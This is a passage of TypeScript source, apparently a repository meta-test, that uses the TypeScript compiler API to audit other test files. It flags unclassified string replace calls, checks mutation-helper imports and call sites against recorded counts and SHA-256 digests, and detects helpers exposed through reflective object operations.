          reviewedTransformCounts.set(reviewedId, (reviewedTransformCounts.get(reviewedId) ?? 0) + 1);
        } else {
          problems.push(`${filename}:${location(node)} has unclassified raw .${method} access`);
        }
      } else if (
        ts.isElementAccessExpression(node) &&
        method === null &&
        !isTypeOnlyAccess(node) &&
        isUnresolvedComputedMethod(node.argumentExpression, methodResolver) &&
        isDynamicComputedMethodUse(node)
      ) {
        problems.push(
          `${filename}:${location(node)} has unclassified dynamic computed method access; replace/replaceAll cannot be excluded`
        );
      }
    }
    if (ts.isBindingElement(node) && ts.isObjectBindingPattern(node.parent)) {
      const method =
        node.propertyName !== undefined && ts.isComputedPropertyName(node.propertyName)
          ? computedMethodText(node.propertyName.expression, methodResolver)
          : staticPropertyText(node.propertyName ?? node.name);
      if (method === "replace" || method === "replaceAll") {
        problems.push(`${filename}:${location(node)} has unclassified raw .${method} binding`);
      } else if (
        node.propertyName !== undefined &&
        ts.isComputedPropertyName(node.propertyName) &&
        method === null &&
        isUnresolvedComputedMethod(node.propertyName.expression, methodResolver)
      ) {
        problems.push(
          `${filename}:${location(node)} has unclassified dynamic computed binding; replace/replaceAll cannot be excluded`
        );
      }
    }
    if (
      (ts.isPropertyAssignment(node) || ts.isShorthandPropertyAssignment(node)) &&
      isDestructuringAssignmentProperty(node)
    ) {
      const method = ts.isComputedPropertyName(node.name)
        ? computedMethodText(node.name.expression, methodResolver)
        : staticPropertyText(node.name);
      if (method === "replace" || method === "replaceAll") {
        problems.push(`${filename}:${location(node)} has unclassified raw .${method} assignment binding`);
      } else if (
        ts.isComputedPropertyName(node.name) &&
        method === null &&
        isUnresolvedComputedMethod(node.name.expression, methodResolver)
      ) {
        problems.push(
          `${filename}:${location(node)} has unclassified dynamic computed assignment binding; replace/replaceAll cannot be excluded`
        );
      }
    }
    ts.forEachChild(node, visit);
  }

  visit(sourceFile);
  for (const reviewed of REVIEWED_ORDINARY_TRANSFORMS) {
    if (reviewed.filename === filename) {
      const actual = reviewedTransformCounts.get(reviewed.id) ?? 0;
      if (actual !== 1) {
        problems.push(`${filename} expected exactly one ${reviewed.id}, found ${actual}`);
      }
    }
  }
  for (const drift of REVIEWED_OWNER_SHA_DRIFT) {
    if (drift.startsWith(`${filename} `)) problems.push(drift);
  }
  REVIEWED_OWNER_SHA_DRIFT.clear();
  return problems;
}

/** Count direct reviewed helper calls, optionally restricted to one exact call identity. */
function exactMutationHelperCallCount(
  filename: string,
  source: string,
  required?: ExactMutationHelperCallIdentity
): number {
  const sourceFile = ts.createSourceFile(filename, source, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  let count = 0;
  function visit(node: ts.Node): void {
    if (
      ts.isCallExpression(node) &&
      ts.isIdentifier(node.expression) &&
      EXACT_MUTATION_HELPERS.has(node.expression.text)
    ) {
      const sourceArgument = node.arguments[0];
      const needleArgument = node.arguments[1];
      const replacementArgument = node.arguments[2];
      if (
        required === undefined ||
        (node.expression.text === required.helper &&
          sourceArgument !== undefined &&
          ts.isIdentifier(sourceArgument) &&
          sourceArgument.text === required.sourceIdentifier &&
          needleArgument !== undefined &&
          ts.isStringLiteral(needleArgument) &&
          needleArgument.text === required.needle &&
          replacementArgument !== undefined &&
          ts.isStringLiteral(replacementArgument) &&
          replacementArgument.text === required.replacement)
      ) {
        count++;
      }
    }
    ts.forEachChild(node, visit);
  }
  visit(sourceFile);
  return count;
}

interface MutationHelperCallCensus {
  readonly count: number;
  readonly sha256: string;
}

/**
 * Freeze ordered helper-call sites and exact call AST text. Non-META files bind the complete
 * source, including Vitest consumers/imports; META binds its complete top-level suite statement
 * to avoid a digest-carrier self-cycle while the sibling timeout oracle pins its suite/hook import.
 */
function exactMutationHelperCallCensus(filename: string, source: string): MutationHelperCallCensus {
  const sourceFile = ts.createSourceFile(filename, source, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  const records: Array<{
    readonly call: string;
    readonly callStart: number;
    readonly owner: string;
    readonly ownerSha256: string;
  }> = [];

  function visit(node: ts.Node): void {
    if (
      ts.isCallExpression(node) &&
      ts.isIdentifier(node.expression) &&
      EXACT_MUTATION_HELPERS.has(node.expression.text)
    ) {
      const owner = mutationHelperCallOwner(node);
      const topLevelOwner = topLevelExecutableOwner(node, sourceFile);
      const authorityOwner = filename === "meta-invariant-coverage.test.ts" ? topLevelOwner : sourceFile;
      records.push({
        call: node.getText(sourceFile),
        callStart: node.getStart(sourceFile),
        owner: owner.id,
        ownerSha256: sourceOwnerSha256(owner.id, authorityOwner, sourceFile)
      });
    }
    ts.forEachChild(node, visit);
  }

  visit(sourceFile);
  return { count: records.length, sha256: sha256Text(JSON.stringify(records)) };
}

/** True when a declaration/import/export position is erased before JavaScript runtime. */
function isErasedRuntimeNode(node: ts.Node): boolean {
  let current: ts.Node | undefined = node;
  while (current !== undefined && !ts.isSourceFile(current)) {
    if (
      ts.isInterfaceDeclaration(current) ||
      ts.isTypeAliasDeclaration(current) ||
      ts.isTypeParameterDeclaration(current) ||
      ts.isTypeQueryNode(current) ||
      ts.isPropertySignature(current) ||
      ts.isMethodSignature(current) ||
      (ts.isHeritageClause(current) && current.token === ts.SyntaxKind.ImplementsKeyword) ||
      (ts.isImportSpecifier(current) && current.isTypeOnly) ||
      (ts.isImportClause(current) && current.isTypeOnly) ||
      (ts.isImportEqualsDeclaration(current) && current.isTypeOnly) ||
      (ts.isExportSpecifier(current) && current.isTypeOnly) ||
      (ts.isExportDeclaration(current) && current.isTypeOnly)
    ) {
      return true;
    }
    if (
      ts.canHaveModifiers(current) &&
      (ts.getModifiers(current)?.some((modifier) => modifier.kind === ts.SyntaxKind.DeclareKeyword) ||
        ((ts.isMethodDeclaration(current) ||
          ts.isPropertyDeclaration(current) ||
          ts.isGetAccessorDeclaration(current) ||
          ts.isSetAccessorDeclaration(current)) &&
          ts.getModifiers(current)?.some((modifier) => modifier.kind === ts.SyntaxKind.AbstractKeyword)))
    ) {
      return true;
    }
    current = current.parent;
  }
  return false;
}

/** True only when an identifier creates a runtime binding that can shadow an imported helper. */
function isValueBindingIdentifier(node: ts.Identifier): boolean {
  if (isErasedRuntimeNode(node)) return false;
  const parent = node.parent;
  return (
    ((ts.isVariableDeclaration(parent) ||
      ts.isParameter(parent) ||
      ts.isFunctionDeclaration(parent) ||
      ts.isFunctionExpression(parent) ||
      ts.isClassDeclaration(parent) ||
      ts.isClassExpression(parent) ||
      ts.isEnumDeclaration(parent) ||
      ts.isModuleDeclaration(parent) ||
      ts.isImportClause(parent) ||
      ts.isImportSpecifier(parent) ||
      ts.isNamespaceImport(parent) ||
      ts.isImportEqualsDeclaration(parent)) &&
      parent.name === node) ||
    (ts.isBindingElement(parent) && parent.name === node)
  );
}

/** Whether one source imports the shared exact-mutation module at runtime. */
function importsExactMutationHelperModule(filename: string, source: string): boolean {
  const sourceFile = ts.createSourceFile(filename, source, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  return sourceFile.statements.some((statement) => {
    if (
      !ts.isImportDeclaration(statement) ||
      !ts.isStringLiteral(statement.moduleSpecifier) ||
      statement.moduleSpecifier.text !== "./helpers/exact-source-mutation.js"
    ) {
      return false;
    }
    const clause = statement.importClause;
    if (clause === undefined) return true;
    if (clause.isTypeOnly) return false;
    if (clause.name !== undefined) return true;
    const bindings = clause.namedBindings;
    if (bindings === undefined || ts.isNamespaceImport(bindings)) return true;
    return bindings.elements.length === 0 || bindings.elements.some((element) => !element.isTypeOnly);
  });
}

/** Require direct, unaliased helper imports and reject every local binding that can shadow them. */
function exactMutationHelperBindingProblems(filename: string, source: string): string[] {
  const expectedImports = EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORTS.get(filename) ?? [];

  const { checker, sourceFile } = bindOracleSource(filename, source);
  const problems: string[] = [];
  const approvedImportIdentifiers = new Set<ts.Identifier>();
  const approvedImportSymbols = new Set<ts.Symbol>();
  const actualImports: string[] = [];
  const helperImports = sourceFile.statements.filter(
    (statement): statement is ts.ImportDeclaration =>
      ts.isImportDeclaration(statement) &&
      ts.isStringLiteral(statement.moduleSpecifier) &&
      statement.moduleSpecifier.text === "./helpers/exact-source-mutation.js"
  );

  if (expectedImports.length > 0 && helperImports.length !== 1) {
    problems.push(
      `${filename} expected exactly one exact-source-mutation helper import, found ${helperImports.length}`
    );
  }
  const importClause = expectedImports.length > 0 ? helperImports[0]?.importClause : undefined;
  if (expectedImports.length > 0) {
    if (
      importClause === undefined ||
      importClause.isTypeOnly ||
      importClause.name !== undefined ||
      importClause.namedBindings === undefined ||
      !ts.isNamedImports(importClause.namedBindings)
    ) {
      problems.push(`${filename} exact-source-mutation helpers must use one named import`);
    }
  }
  if (importClause?.namedBindings !== undefined && ts.isNamedImports(importClause.namedBindings)) {
    for (const element of importClause.namedBindings.elements) {
      const importedName = element.propertyName?.text ?? element.name.text;
      const localName = element.name.text;
      if (element.isTypeOnly) {
        problems.push(`${filename} imports exact mutation helper ${importedName} as type-only`);
        continue;
      }
      if (importedName !== localName) {
        problems.push(`${filename} aliases exact mutation helper ${importedName} as ${localName}`);
        continue;
      }
      actualImports.push(localName);
      approvedImportIdentifiers.add(element.name);
      const symbol = runtimeValueSymbolAt(checker, element.name);
      if (symbol !== undefined) approvedImportSymbols.add(symbol);
    }
  }

  const expected = [...expectedImports].sort();
  const actual = actualImports.sort();
  if (actual.join("\0") !== expected.join("\0")) {
    problems.push(`${filename} expected exact helper imports ${expected.join(", ")}, found ${actual.join(", ")}`);
  }
  const resolvesToApprovedImport = (identifier: ts.Identifier): boolean => {
    const symbol = runtimeValueSymbolAt(checker, identifier);
    return symbol !== undefined && approvedImportSymbols.has(symbol);
  };

  function visit(node: ts.Node): void {
    if (
      ts.isIdentifier(node) &&
      EXACT_MUTATION_HELPERS.has(node.text) &&
      isValueBindingIdentifier(node) &&
      !approvedImportIdentifiers.has(node)
    ) {
      const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
      problems.push(
        `${filename}:${position.line + 1}:${position.character + 1} shadows exact mutation helper ${node.text}`
      );
    }
    if (
      ts.isIdentifier(node) &&
      !approvedImportIdentifiers.has(node) &&
      !isErasedRuntimeNode(node) &&
      resolvesToApprovedImport(node) &&
      (!ts.isCallExpression(node.parent) || node.parent.expression !== node)
    ) {
      const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
      problems.push(
        `${filename}:${position.line + 1}:${position.character + 1} uses exact mutation helper ${node.text} outside a direct censused call`
      );
    }
    ts.forEachChild(node, visit);
  }
  visit(sourceFile);
  return problems;
}

/** Reject statically helper-spelled member/property surfaces that evade Identifier-call censuses. */
function exactMutationHelperMemberSurfaceProblems(filename: string, source: string): string[] {
  const { checker, sourceFile } = bindOracleSource(filename, source);
  const methodResolver = computedMethodResolver(checker);
  const operationResolver = reflectiveOperationResolver(sourceFile, checker, methodResolver);
  const assignmentSources = new Map<ts.Symbol, ts.Expression[]>();
  const problems: string[] = [];
  const report = (helper: string, node: ts.Node): void => {
    const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
    problems.push(
      `${filename}:${position.line + 1}:${position.character + 1} exposes exact mutation helper ${helper} through a member/property surface`
    );
  };
  const helperNamesFromValues = (values: ReadonlySet<string>): string[] =>
    [...values].filter((value) => EXACT_MUTATION_HELPERS.has(value)).sort();
  const helperNamesFromProperty = (name: ts.PropertyName): string[] => {
    if (ts.isComputedPropertyName(name)) {
      return helperNamesFromValues(methodResolver.resolve(name.expression).values);
    }
    const text = staticPropertyText(name);
    return text !== null && EXACT_MUTATION_HELPERS.has(text) ? [text] : [];
  };
  const reportAll = (helpers: readonly string[], node: ts.Node): void => {
    for (const helper of helpers) report(helper, node);
  };
  function collectAssignmentSources(node: ts.Node): void {
    if (ts.isBinaryExpression(node) && isAliasAssignmentToken(node.operatorToken.kind)) {
      const left = unwrapStaticExpression(node.left);
      if (ts.isIdentifier(left)) {
        const symbol = checker.getSymbolAtLocation(left);
        if (symbol !== undefined) {
          const sources = assignmentSources.get(symbol) ?? [];
          sources.push(node.right);
          assignmentSources.set(symbol, sources);
        }
      }
    }
    ts.forEachChild(node, collectAssignmentSources);
  }
  collectAssignmentSources(sourceFile);

  /** Resolve helper-spelled keys inside an Object.fromEntries iterable. */
  function helperNamesFromEntryIterable(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): string[] {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return [
        ...helperNamesFromEntryIterable(current.whenTrue, resolving),
        ...helperNamesFromEntryIterable(current.whenFalse, resolving)
      ];
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result === undefined ? [] : helperNamesFromEntryIterable(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return helperNamesFromEntryIterable(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return [
        ...helperNamesFromEntryIterable(current.left, resolving),
        ...helperNamesFromEntryIterable(current.right, resolving)
      ];
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return [
        ...helperNamesFromEntryIterable(current.right, resolving),
        ...(current.operatorToken.kind === ts.SyntaxKind.EqualsToken
          ? []
          : helperNamesFromEntryIterable(current.left, resolving))
      ];
    }
    if (ts.isIdentifier(current)) {
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return [];
      const nextResolving = new Set([...resolving, symbol]);
      const declarations = symbol.declarations ?? [];
      const sources: ts.Expression[] = [...(assignmentSources.get(symbol) ?? [])];
      if (declarations.length === 1) {
        const declaration = declarations[0];
        if (
          declaration !== undefined &&
          ts.isVariableDeclaration(declaration) &&
          ts.isIdentifier(declaration.name) &&
          declaration.initializer !== undefined
        ) {
          sources.unshift(declaration.initializer);
        }
      }
      return sources.flatMap((sourceExpression) => helperNamesFromEntryIterable(sourceExpression, nextResolving));
    }
    if (ts.isNewExpression(current)) {
      const firstArgument = current.arguments?.[0];
      return firstArgument === undefined ? [] : helperNamesFromEntryIterable(firstArgument, resolving);
    }
    if (!ts.isArrayLiteralExpression(current)) return [];
    const helpers = new Set<string>();
    for (const element of current.elements) {
      if (ts.isOmittedExpression(element)) continue;
      if (ts.isSpreadElement(element)) {
        for (const helper of helperNamesFromEntryIterable(element.expression, resolving)) helpers.add(helper);
        continue;
      }
      const entry = unwrapStaticExpression(element);
      if (ts.isArrayLiteralExpression(entry)) {
        const key = entry.elements[0];
        if (key !== undefined && !ts.isOmittedExpression(key) && !ts.isSpreadElement(key)) {
          for (const helper of helperNamesFromValues(methodResolver.resolve(key).values)) helpers.add(helper);
        }
      } else {
        for (const helper of helperNamesFromEntryIterable(entry, resolving)) helpers.add(helper);
      }
    }
    return [...helpers].sort();
  }

  /** Resolve exact keys written by Object.assign/defineProperties carriers. */
  function helperNamesFromObjectCarrier(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): string[] {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return [
        ...helperNamesFromObjectCarrier(current.whenTrue, resolving),
        ...helperNamesFromObjectCarrier(current.whenFalse, resolving)
      ];
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result === undefined ? [] : helperNamesFromObjectCarrier(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return helperNamesFromObjectCarrier(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return [
        ...helperNamesFromObjectCarrier(current.left, resolving),
        ...helperNamesFromObjectCarrier(current.right, resolving)
      ];
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return [
        ...helperNamesFromObjectCarrier(current.right, resolving),
        ...(current.operatorToken.kind === ts.SyntaxKind.EqualsToken
          ? []
          : helperNamesFromObjectCarrier(current.left, resolving))
      ];
    }
    if (ts.isIdentifier(current)) {
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol === undefined || resolving.has(symbol)) return [];
      const nextResolving = new Set([...resolving, symbol]);
      const sources: ts.Expression[] = [...(assignmentSources.get(symbol) ?? [])];
      const declarations = symbol.declarations ?? [];
      if (declarations.length === 1) {
        const declaration = declarations[0];
        if (
          declaration !== undefined &&
          ts.isVariableDeclaration(declaration) &&
          ts.isIdentifier(declaration.name) &&
          declaration.initializer !== undefined
        ) {
          sources.unshift(declaration.initializer);
        }
      }
      return sources.flatMap((sourceExpression) => helperNamesFromObjectCarrier(sourceExpression, nextResolving));
    }
    if (ts.isObjectLiteralExpression(current)) {
      const helpers = new Set<string>();
      for (const property of current.properties) {
        if (
          ts.isPropertyAssignment(property) ||
          ts.isShorthandPropertyAssignment(property) ||
          ts.isMethodDeclaration(property) ||
          ts.isGetAccessorDeclaration(property) ||
          ts.isSetAccessorDeclaration(property)
        ) {
          for (const helper of helperNamesFromProperty(property.name)) helpers.add(helper);
        }
        if (ts.isSpreadAssignment(property)) {
          for (const helper of helperNamesFromObjectCarrier(property.expression, resolving)) helpers.add(helper);
        }
      }
      return [...helpers].sort();
    }
    if (ts.isCallExpression(current)) {
      const operations = operationResolver.resolve(current.expression);
      if (operations.has("object.fromEntries")) {
        const entries = current.arguments[0];
        return entries === undefined ? [] : helperNamesFromEntryIterable(entries, resolving);
      }
      if (operations.has("object.assign")) {
        return current.arguments.slice(1).flatMap((argument) => helperNamesFromObjectCarrier(argument, resolving));
      }
    }
    return [];
  }

  interface OperationTarget {
    readonly operation: ReflectiveOperationKind;
    readonly prefix: readonly ts.Expression[];
  }
  const expressionValueSources = (identifier: ts.Identifier): readonly ts.Expression[] => {
    const symbol = checker.getSymbolAtLocation(identifier);
    if (symbol === undefined) return [];
    const sources: ts.Expression[] = [...(assignmentSources.get(symbol) ?? [])];
    const declarations = symbol.declarations ?? [];
    if (declarations.length === 1) {
      const declaration = declarations[0];
      if (
        declaration !== undefined &&
        ts.isVariableDeclaration(declaration) &&
        ts.isIdentifier(declaration.name) &&
        declaration.initializer !== undefined
      ) {
        sources.unshift(declaration.initializer);
      }
    }
    return sources;
  };
  function operationTargets(
    expression: ts.Expression,
    resolving: ReadonlySet<ts.Symbol> = new Set()
  ): OperationTarget[] {
    const current = unwrapStaticExpression(expression);
    if (ts.isConditionalExpression(current)) {
      return [...operationTargets(current.whenTrue, resolving), ...operationTargets(current.whenFalse, resolving)];
    }
    if (ts.isCommaListExpression(current)) {
      const result = current.elements[current.elements.length - 1];
      return result === undefined ? [] : operationTargets(result, resolving);
    }
    if (ts.isBinaryExpression(current) && current.operatorToken.kind === ts.SyntaxKind.CommaToken) {
      return operationTargets(current.right, resolving);
    }
    if (ts.isBinaryExpression(current) && isLogicalValueToken(current.operatorToken.kind)) {
      return [...operationTargets(current.left, resolving), ...operationTargets(current.right, resolving)];
    }
    if (ts.isBinaryExpression(current) && isAliasAssignmentToken(current.operatorToken.kind)) {
      return [
        ...operationTargets(current.right, resolving),
        ...(current.operatorToken.kind === ts.SyntaxKind.EqualsToken ? [] : operationTargets(current.left, resolving))
      ];
    }
    if (ts.isCallExpression(current)) {
      const callee = unwrapStaticExpression(current.expression);
      if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
        const invocations = ts.isPropertyAccessExpression(callee)
          ? new Set([callee.name.text])
          : methodResolver.resolve(callee.argumentExpression).values;
        if (invocations.has("bind")) {
          return operationTargets(callee.expression, resolving).map((target) => ({
            operation: target.operation,
            prefix: [...target.prefix, ...current.arguments.slice(1)]
          }));
        }
      }
    }
    if (ts.isIdentifier(current)) {
      const symbol = checker.getSymbolAtLocation(current);
      if (symbol !== undefined && !resolving.has(symbol)) {
        const sources = expressionValueSources(current);
        if (sources.length > 0) {
          const nextResolving = new Set([...resolving, symbol]);
          const targets = sources.flatMap((sourceExpression) => operationTargets(sourceExpression, nextResolving));
          if (targets.length > 0) return targets;
        }
      }
    }
    return [...operationResolver.resolve(current)].map((operation) => ({ operation, prefix: [] }));
  }
  const appliedArguments = (expression: ts.Expression | undefined): readonly ts.Expression[] | null => {
    if (expression === undefined) return null;
    const current = unwrapStaticExpression(expression);
    if (!ts.isArrayLiteralExpression(current)) return null;
    const argumentsList: ts.Expression[] = [];
    for (const element of current.elements) {
      if (ts.isOmittedExpression(element)) continue;
      if (ts.isSpreadElement(element)) {
        const spread = appliedArguments(element.expression);
        if (spread === null) return null;
        argumentsList.push(...spread);
      } else {
        argumentsList.push(element);
      }
    }
    return argumentsList;
  };
  const normalizedOperationInvocations = (
    call: ts.CallExpression
  ): Array<{ readonly operation: ReflectiveOperationKind; readonly argumentsList: readonly ts.Expression[] }> => {
    const callee = unwrapStaticExpression(call.expression);
    if (ts.isPropertyAccessExpression(callee) || ts.isElementAccessExpression(callee)) {
      const invocations = ts.isPropertyAccessExpression(callee)
        ? new Set([callee.name.text])
        : methodResolver.resolve(callee.argumentExpression).values;
      if (invocations.has("call")) {
        return operationTargets(callee.expression).map((target) => ({
          argumentsList: [...target.prefix, ...call.arguments.slice(1)],
          operation: target.operation
        }));
      }
      if (invocations.has("apply")) {
        const argumentsList = appliedArguments(call.arguments[1]);
        if (argumentsList !== null) {
          return operationTargets(callee.expression).map((target) => ({
            argumentsList: [...target.prefix, ...argumentsList],
            operation: target.operation
          }));
        }
      }
    }
    if (operationResolver.resolve(call.expression).has("reflect.apply")) {
      const targetExpression = call.arguments[0];
      const argumentsList = appliedArguments(call.arguments[2]);
      if (targetExpression !== undefined && argumentsList !== null) {
        return operationTargets(targetExpression).map((target) => ({
          argumentsList: [...target.prefix, ...argumentsList],
          operation: target.operation
        }));
      }
    }
    return operationTargets(call.expression)
      .filter((target) => target.operation !== "reflect.apply")
      .map((target) => ({
        argumentsList: [...target.prefix, ...call.arguments],
        operation: target.operation
      }));
  };

  function visit(node: ts.Node): void {
    if (ts.isCallExpression(node)) {
      for (const invocation of normalizedOperationInvocations(node)) {
        if (
          invocation.operation === "object.descriptor" ||
          invocation.operation === "object.define" ||
          invocation.operation === "reflect.descriptor" ||
          invocation.operation === "reflect.define" ||
          invocation.operation === "reflect.get" ||
          invocation.operation === "reflect.set"
        ) {
          const propertyKey = invocation.argumentsList[1];
          if (propertyKey !== undefined) {
            reportAll(helperNamesFromValues(methodResolver.resolve(propertyKey).values), propertyKey);
          }
        }
        if (invocation.operation === "object.fromEntries") {
          const entries = invocation.argumentsList[0];
          if (entries !== undefined) reportAll(helperNamesFromEntryIterable(entries), entries);
        }
        if (invocation.operation === "object.definePlural") {
          const descriptors = invocation.argumentsList[1];
          if (descriptors !== undefined) reportAll(helperNamesFromObjectCarrier(descriptors), descriptors);
        }
        if (invocation.operation === "object.assign") {
          for (const sourceArgument of invocation.argumentsList.slice(1)) {
            reportAll(helperNamesFromObjectCarrier(sourceArgument), sourceArgument);
          }
        }
      }
    }
    if (
      (ts.isPropertyAccessExpression(node) || ts.isElementAccessExpression(node)) &&
      !isErasedRuntimeNode(node) &&
      !isTypeOnlyAccess(node)
    ) {
      const helpers = ts.isPropertyAccessExpression(node)
        ? helperNamesFromProperty(node.name)
        : helperNamesFromValues(methodResolver.resolve(node.argumentExpression).values);
      reportAll(helpers, node);
    } else if (
      ts.isBindingElement(node) &&
      node.propertyName !== undefined &&
      !isErasedRuntimeNode(node) &&
      !isTypeOnlyAccess(node)
    ) {
      reportAll(helperNamesFromProperty(node.propertyName), node.propertyName);
    } else if (
      (ts.isPropertyAssignment(node) ||
        ts.isShorthandPropertyAssignment(node) ||
        ts.isMethodDeclaration(node) ||
        ts.isGetAccessorDeclaration(node) ||
        ts.isSetAccessorDeclaration(node) ||
        ts.isPropertyDeclaration(node)) &&
      !isErasedRuntimeNode(node) &&
      !isTypeOnlyAccess(node)
    ) {
      reportAll(helperNamesFromProperty(node.name), node.name);
    } else if (ts.isImportSpecifier(node) && node.propertyName !== undefined && !isErasedRuntimeNode(node)) {
      reportAll(helperNamesFromProperty(node.propertyName), node.propertyName);
    } else if (ts.isExportSpecifier(node) && !isErasedRuntimeNode(node)) {
      const names = [node.propertyName, node.name].filter(
        (name): name is ts.Identifier | ts.StringLiteral => name !== undefined
      );
      const seen = new Set<string>();
      for (const name of names) {
        for (const helper of helperNamesFromProperty(name)) {
          if (seen.has(helper)) continue;
          seen.add(helper);
          report(helper, name);
        }
      }
    } else if (ts.isNamespaceExport(node) && !isErasedRuntimeNode(node)) {
      const helpers = helperNamesFromProperty(node.name);
      reportAll(helpers, node.name);
    }
    ts.forEachChild(node, visit);
  }

  visit(sourceFile);
  return problems;
}

/** Keep one historical local-helper authority closed to its two self-audited Identifier forms. */
function localExactMutationHelperAuthorityProblems(
  filename: string,
  source: string,
  allowedHelpers: readonly string[]
): string[] {
  const sourceFile = ts.createSourceFile(filename, source, ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  const allowed = new Set(allowedHelpers);
  const problems: string[] = [];
  if (importsExactMutationHelperModule(filename, source)) {
    problems.push(`${filename} local exact-mutation authority must not import the shared helper module`);
  }

  function visit(node: ts.Node): void {
    if (ts.isIdentifier(node) && EXACT_MUTATION_HELPERS.has(node.text) && isValueBindingIdentifier(node)) {
      const reviewedDefinition =
        allowed.has(node.text) &&
        ts.isFunctionDeclaration(node.parent) &&
        node.parent.name === node &&
        node.parent.parent === sourceFile;
      if (!reviewedDefinition) {
        const position = sourceFile.getLineAndCharacterOfPosition(node.getStart(sourceFile));
        problems.push(
          `${filename}:${position.line + 1}:${position.character + 1} binds unreviewed local exact mutation helper ${node.text}`
        );
      }
    }
    if (
      ts.isCallExpression(node) &&
      ts.isIdentifier(node.expression) &&
      EXACT_MUTATION_HELPERS.has(node.expression.text) &&
      !allowed.has(node.expression.text)
    ) {
      const position = sourceFile.getLineAndCharacterOfPosition(node.expression.getStart(sourceFile));
      problems.push(
        `${filename}:${position.line + 1}:${position.character + 1} calls unreviewed local exact mutation helper ${node.expression.text}`
      );
    }
    ts.forEachChild(node, visit);
  }

  visit(sourceFile);
  return problems;
}

/** Bind every helper-spelled runtime surface to either the shared helper census or one exact local authority. */
function repositoryMutationHelperSurfaceProblems(filename: string, source: string): string[] {
  if (filename === EXACT_MUTATION_HELPER_IMPLEMENTATION_FILE) return [];

  const problems = exactMutationHelperMemberSurfaceProblems(filename, source);
  const localAuthority = LOCAL_EXACT_MUTATION_HELPER_AUTHORITIES.get(filename);
  if (localAuthority !== undefined) {
    problems.push(...localExactMutationHelperAuthorityProblems(filename, source, localAuthority));
    return problems;
  }
  if (
    EXPECTED_REPOSITORY_MUTATION_HELPER_IMPORTS.get(filename) === undefined &&
    importsExactMutationHelperModule(filename, source)
  ) {
    problems.push(`${filename} imports exact mutation helpers but is absent from their binding census`);
  }
  problems.push(...exactMutationHelperBindingProblems(filename, source));
  const expectedCalls = EXPECTED_REPOSITORY_MUTATION_HELPER_CALLS.get(filename);
  const actualCalls = exactMutationHelperCallCensus(filename, source);
  if (expectedCalls === undefined) {
    if (actualCalls.count !== 0) {
      problems.push(
        `${filename} has ${actualCalls.count} direct exact mutation-helper call(s) but is absent from their call census`
      );
    }
  } else {
    if (actualCalls.count !== expectedCalls.count) {
      problems.push(
        `${filename} exact mutation-helper count drifted; expected ${expectedCalls.count}, found ${actualCalls.count}`
      );
    }
    if (actualCalls.sha256 !== expectedCalls.sha256) {
      problems.push(
        `${filename} exact mutation-helper identity drifted; expected ${expectedCalls.sha256}, found ${actualCalls.sha256}`
      );
    }
  }
  return problems;
}

interface SourceReaderCandidateFacts {
  readonly candidateReads: number;
  readonly candidateReadSha256: string;
}

/** Return the single const initializer that statically supplies one identifier. */
function staticConstInitializer(identifier: ts.Identifier, checker: ts.TypeChecker): ts.Expression | null {
  const symbol = checker.getSymbolAtLocation(identifier);
  if (symbol === undefined || symbol.declarations?.length !== 1) return null;
  const declaration = symbol.declarations[0];
  if (
    declaration === undefined ||
    !ts.isVariableDeclaration(declaration) ||
    declaration.initializer === undefined ||
    !ts.isVariableDeclarationList(declaration.parent) ||
    (declaration.parent.flags & ts.NodeFlags.Const) === 0
  ) {
    return null;
  }
  return declaration.initializer;
}

/** Recognize a checked-in production-source path, including static const carriers. */
function namesProductionSourcePath(expression: ts.Expression, checker: ts.TypeChecker): boolean {
  const fragments: string[] = [];
  const resolving = new Set<ts.Symbol>();
  function visit(node: ts.Node): void {
    if (ts.isStringLiteralLike(node)) {
      fragments.push(node.text.split("\\").join("/"));
      return;
    }
    if (ts.isTemplateHead(node) || ts.isTemplateMiddle(node) || ts.isTemplateTail(node)) {
      fragments.push(node.text.split("\\").join("/"));
      return;
    }
    if (ts.isIdentifier(node)) {
      const symbol = checker.getSymbolAtLocation(node);
      if (symbol === undefined || resolving.has(symbol)) return;
      const initializer = staticConstInitializer(node, checker);
      if (initializer === null) return;
      resolving.add(symbol);
      visit(initializer);
      resolving.delete(symbol);
      return;
    }
    ts.forEachChild(node, visit);
  }
  visit(expression);
  // A static `src` path segment is sufficient even when the basename is
  // dynamic; excluding it would let a new loop-carried source reader evade census.
  const productionPath = /(?:^|\/+|\.\.)src(?:\/+|$)/u;
  return (
    fragments.some((fragment) => productionPath.test(fragment)) ||
    productionPath.test(fragments.join("")) ||
    productionPath.test(fragments.join("/"))
  );
}

/** Require repository-root evidence before treating a detached `src` enumeration as production. */
function hasProductionSourceRootAnchor(expression: ts.Expression, checker: ts.TypeChecker): boolean {
  const resolving = new Set<ts.Symbol>();
  let anchored = false;
  function visit(node: ts.Node): void {
    if (anchored) return;
    if (ts.isIdentifier(node) && (node.text === "repoRoot" || node.text === "__dirname")) {
